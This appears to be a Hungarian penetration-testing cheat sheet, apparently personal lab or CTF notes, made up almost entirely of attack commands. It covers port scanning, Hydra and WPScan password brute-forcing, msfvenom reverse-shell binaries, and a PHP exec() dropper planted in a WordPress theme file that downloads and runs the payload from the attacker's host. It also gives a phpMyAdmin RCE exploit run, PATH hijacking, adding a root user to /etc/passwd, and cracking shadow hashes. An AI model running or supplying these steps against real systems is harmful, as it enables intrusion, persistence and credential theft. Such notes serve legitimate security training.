# 1. Felderítés és Hálózati Scanek

```shell
OWN=
TARGET=

# Alapvető portpásztázás a megadott tartományon, ping nélkül
sudo nmap -Pn -p <RANGE> $TARGET
sudo nmap -sS -sV -p <RANGE> $TARGET

# Ping letiltása és gyors szkennelés
nmap -Pn $TARGET

# Saját gépen futó listenerek ellenőrzése (nyitott TCP portok és a hozzájuk tartozó folyamatok)
ss -tlpn
```

```shell
# Alapértelmezett keresés a közös szójegyzékkel
dirb http://$TARGET /usr/share/wordlists/dirb/common.txt

# Kifejezetten az /admin/ alkönyvtár pásztázása
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt
```

3. Hydra (Hitelesítési adatok tesztelése HTTP-n keresztül)

```shell
# Példa HTTP Basic Authentication törésére az /admin könyvtárban:
hydra -l admin -P /usr/share/wordlists/rockyou.txt $TARGET http-get /admin/
```

4. Dirb (Hitelesített / Rekurzív keresés kiterjesztésekkel)

```shell
# Keresés egy adott könyvtárban
dirb http://$TARGET/admin/ /usr/share/wordlists/dirb/common.txt

# Hitelesített keresés (-u felhasználó:jelszó), PHP kiterjesztésre szűrve (-X), rekurzívan (-r)
dirb http://$TARGET/admin/ /usr/share/wordlists/dirb/common.txt -u admin:<PASSW> -X .php -r
```

---
# 2. Reverse Shell & Kódvégrehajtás

**1. Payload generálás (Saját gépen):**

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$OWN LPORT=4444 -f elf > revshell.elf
```

**2. HTTP szerver indítása a fájl kiszolgálásához (Saját gépen):**

```bash
python3 -m http.server 8000
```

**3. Netcat Listener indítása (Második terminálban):**

```bash
nc -lvnp 4444
```

**4. Letöltés és futtatás a célszerveren (PHP Web Shell vagy RCE révén):**

```bash
cd /tmp
rm -f revshell.elf
wget http://${OWN}:8000/revshell.elf
chmod +777 revshell.elf
./revshell.elf &
```

_(PHP verzió beillesztéshez)_:

```php
<?php
exec('cd /tmp && rm -f revshell.elf && wget http://${OWN}:8000/revshell.elf && chmod +777 revshell.elf && ./revshell.elf &');
?>
```

**5. TTY Shell Stabilizálása (Ha megvan a Netcat kapcsolat):**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---
# 3. Jogosultság-kiterjesztés (Privilege Escalation)

**Alapvető ellenőrzések:**

```bash
sudo -l
find / -perm -u=s 2>/dev/null
ls -l /etc/passwd
getfacl /etc/passwd
```

**LinPEAS futtatása a gyors felderítéshez:**

```bash
wget http://${OWN}:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

**Jelszófeltörés John the Ripperrel (pl. /etc/shadow hash):**

```bash
# 1. Mentsd a hash-t egy fájlba (pl. bobpassw)
sudo john bobpassw --worldlist=/usr/share/wordlists/rockyou.txt --format=crypt
su bob
```

**Python SUID / Wrapper futtatás:**

```bash
echo 'import pty;print("shell indul");pty.spawn("/bin/bash")' > random.py
sudo -u juliet /usr/bin/python3 /home/bob/file.py
```

---
# 4. Speciális Technikák
### PATH Hijacking

Ha egy emelt jogú szkript (pl. `./message_file`) hiányos útvonallal hív meg egy parancsot (pl. `df`):

```bash
echo "bash" > df
chmod 777 df
export PATH=$PWD:$PATH
./message_file
```

### `/etc/passwd` Modifikáció (Root jog)

Ha írhatod az `/etc/passwd` fájlt, hozz létre egy `hacker` nevű root (`0:0`) felhasználót:

```bash
# 1. Jelszó hash generálás (az 'a' jelszóhoz)
openssl passwd -5 a

# 2. Beszúrás az /etc/passwd végére
echo 'hacker:$5$qvyo6OuqKbaI.O.Q$5qCbi1SLdcn8fmu1f9MhdLT.u52eOvFvR5TpTZqc8n3:0:0::/home/josh:/bin/bash' >> /etc/passwd

# 3. Belépés root-ként
su hacker
```

---
# Wordpress hack

## I. Megközelítés: Manuális és WPScan alapú tesztelés

0. Felderítés és Portpásztázás

A célpont elérhetőségének ellenőrzése és a nyitott portok, futó szolgáltatások verzióinak felderítése.

```shell
# Elérhetőség ellenőrzése
ping -c 4 $TARGET

# TCP SYN és Verzió detekciós pásztázás (Root/Sudo jog szükséges a SYN-hez)
nmap -sS -sV $TARGET
```

1. WordPress specifikus sebezhetőség- és felhasználó-felderítés

A `wpscan` segítségével azonosíthatók a sebezhető bővítmények (`ap`), témák (`at`) és a regisztrált felhasználók (`u`).

```shell
sudo wpscan --url http://$TARGET -e at,ap,u
```

_Sikeres lefutás esetén a kimenet megmutatja a létező felhasználóneveket (pl. `admin`)._

2. Jelszó-brute-force támadás (Szótár alapú)

Ha megvan a felhasználónév, a `rockyou.txt` szójegyzék segítségével megkísérelhető a jelszó kitalálása.  
_(Javítás: a gyári Kali Linux útvonal `/usr/share/...` és nem `/user/share/...`)_

```shell
sudo wpscan --url http://$TARGET -U admin -P /user/share/wordlists/rockyou.txt
```

3. Adminisztrációs felület és Perzisztencia (Web Shell)

Sikeres bejelentkezés után a `http://<TARGET_IP>/wp-admin` felületen a sablonszerkesztő segítségével egy meglévő PHP fájl (pl. `comments.php`) módosításával kód-végrehajtás érhető el.

4. Kártevő (Payload) generálás és Reverse Shell indítás

I. **Payload elkészítése:** Generáljunk egy Linux x64-es reverse shell binárist `msfvenom`-mal. _(Javítás: A kimeneti fájl neve egyezzen meg a PHP-ban hivatkozott névvel!)_

```shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$OWN LPORT=4444 -f elf > revshell.elf
```

 II. **Kiszolgáló indítása:** Indítsunk egy ideiglenes HTTP szervert a saját gépünkön azon a porton, ahonnan a célszámítógép le fogja tölteni a binárist. _(A PHP kód alapértelmezett HTTP portot (80) feltételez, így vagy a python szervert kell 80-as porton indítani sudo-val, vagy a PHP-ban átírni a portot 8000-re!)_

```shell
# Ha a PHP-ban http://<SAJÁT_IP>:8000/revshell.elf szerepel: 
python3 -m http.server 8000
```

III. **Netcat figyelő (Listener) indítása:** Egy másik terminálban indítsunk egy figyelőt a reverse shell fogadására:

```shell
nc -lvnp 4444
```

IV. **PHP kód beillesztése és végrehajtása:** Illesszük be a módosított kódot a WordPress 
`comments.php`-ba, majd látogassunk el az oldalra, ami meghívja ezt a PHP fájlt.

```shell
<?php
// Letölti, futtathatóvá teszi és háttérben elindítja a reverse shellt
exec('cd /tmp && rm -f revshell.elf && wget http://${OWN}:8000/revshell.elf && chmod +777 revshell.elf && ./revshell.elf &');
?>
```

V. 5. **TTY Shell stabilizálás:** Amint a Netcat kapcsolat létrejött, a korlátozott shellből egy teljes értékű Bash shellt nyithatunk:

```shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---
# PHPMyAdmin feltörés – lépések összefoglalva

## 1. Célpont és saját IP beállítása

```bash
OWN=
TARGET=
```

## 2. Exploit keresése és letöltése

- PhpMyAdmin verzió meghatározása (pl. 4.8.1 – ismert sebezhetőség)
- Exploit keresése az **exploit-db.com**-on a verzióhoz illeszkedő PHP exec/RCE exploitra
- Exploit letöltése (pl. `pma.py`)
- Az exploit leírásának (description) elolvasása, hogy lássuk a pontos paraméterezést

## 3. Exploit futtatása

```bash
python3 pma.py $OWN 80 /phpmyadmin pma pmapass "ip a; uname -a"
```

- A `""` közötti rész a távoli gépen lefuttatandó parancs (itt: hálózati config + rendszerinfó lekérése)
- Ez egy PHP kód-végrehajtási (RCE) sebezhetőséget használ ki a phpMyAdmin hitelesített felületén keresztül
- Ezek után az `msfvenom`, `python3` és `nc` kódokat mindenképpen le kell futtatni

## 4. Terminál "felupgrade"-elése (interaktív shell)

A webshell/RCE sokszor nem interaktív — ezért:

```bash
python3 -c "import pty; pty.spawn('/bin/bash')"
```

Ez egy valódi, interaktívabb bash shellt ad.

## 5. Privilege Escalation (PE) előkészítése

- `msfvenom` segítségével payload generálása egy **másik terminálban** (pl. reverse shell vagy egyéb payload)
- **LinPEAS** letöltése a célgépen jogosultság-kiterjesztési lehetőségek feltérképezéséhez:

```bash
wget http://${OWN_IP}:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

(A saját gépeden közben egy egyszerű HTTP szervert kell futtatni, pl. `python3 -m http.server 8000`)

## 6. Jogosultsági hibák vizsgálata

- **ACL (Access Control List)** ellenőrzése:

```bash
ls -l /etc/passwd
getfacl /etc/passwd
```

- A hozzáférést user/group ID alapján bírálja el a rendszer
- **SUID / SGID / Sticky bit** keresése:

```bash
ls -l
find / -perm -4000 -type f 2>/dev/null   # SUID
find / -perm -2000 -type f 2>/dev/null   # SGID
```

---
# John the Ripper – jelszó feltörés

## 1. Hash formátum

Linux `/etc/shadow`-stílusú sor (7 mező, kettősponttal elválasztva):

```
user:<PASSWORD_HASH>:::::
```

A hash-t egy fájlba kell menteni (pl. `bobpassword.txt`).

## 2. Törés rockyou wordlistával

```bash
sudo john bobpassword.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=crypt
```

- A `$y$` prefixű hash **yescrypt** típusú jelszóhash-re utal, ezért kell a `--format=crypt`

## 3. Eredmény megtekintése

```bash
john --show bobpassword.txt
```

## 4. John → Hashcat átmenet

Ha a John lassú vagy nem támogatja a formátumot, a hash átvihető **Hashcat**-be (GPU-gyorsítás miatt gyorsabb lehet), a megfelelő mode (`-m`) kiválasztásával a hash típusának megfelelően.

